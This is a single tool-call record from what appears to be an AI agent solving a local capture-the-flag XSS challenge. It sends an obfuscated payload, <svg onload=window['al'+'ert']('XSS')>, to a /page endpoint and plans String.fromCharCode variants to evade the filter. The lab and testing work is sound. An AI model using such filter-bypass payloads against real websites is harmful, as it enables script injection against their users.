# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 弹窗阻塞超时表明绕过payload已执行，改用HTTP请求检查响应体与Set-Cookie中是否携带flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若响应仍报过滤错误则改用 String.fromCharCode 变体并复查过滤规则","directly_call_identifier":"check_bypass_payload_response_flag","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32863","concurrent":1,"https":"no","max-body-size":8192,"method":"GET","paths":"/page","query-params":"name=\u003csvg onload=window['al'+'ert']('XSS')\u003e","timeout":10},"human_readable_thought":"弹窗阻塞超时表明绕过payload已执行，改用HTTP请求检查响应体与Set-Cookie中是否携带flag","identifier":"check_flag_in_response","next_movements":[{"content":"用HTTP请求核验 window['al'+'ert']('XSS') payload 的服务端响应，检查响应体与 Set-Cookie 中的 flag","id":"test_payloads_browser","op":"doing"}]}
```

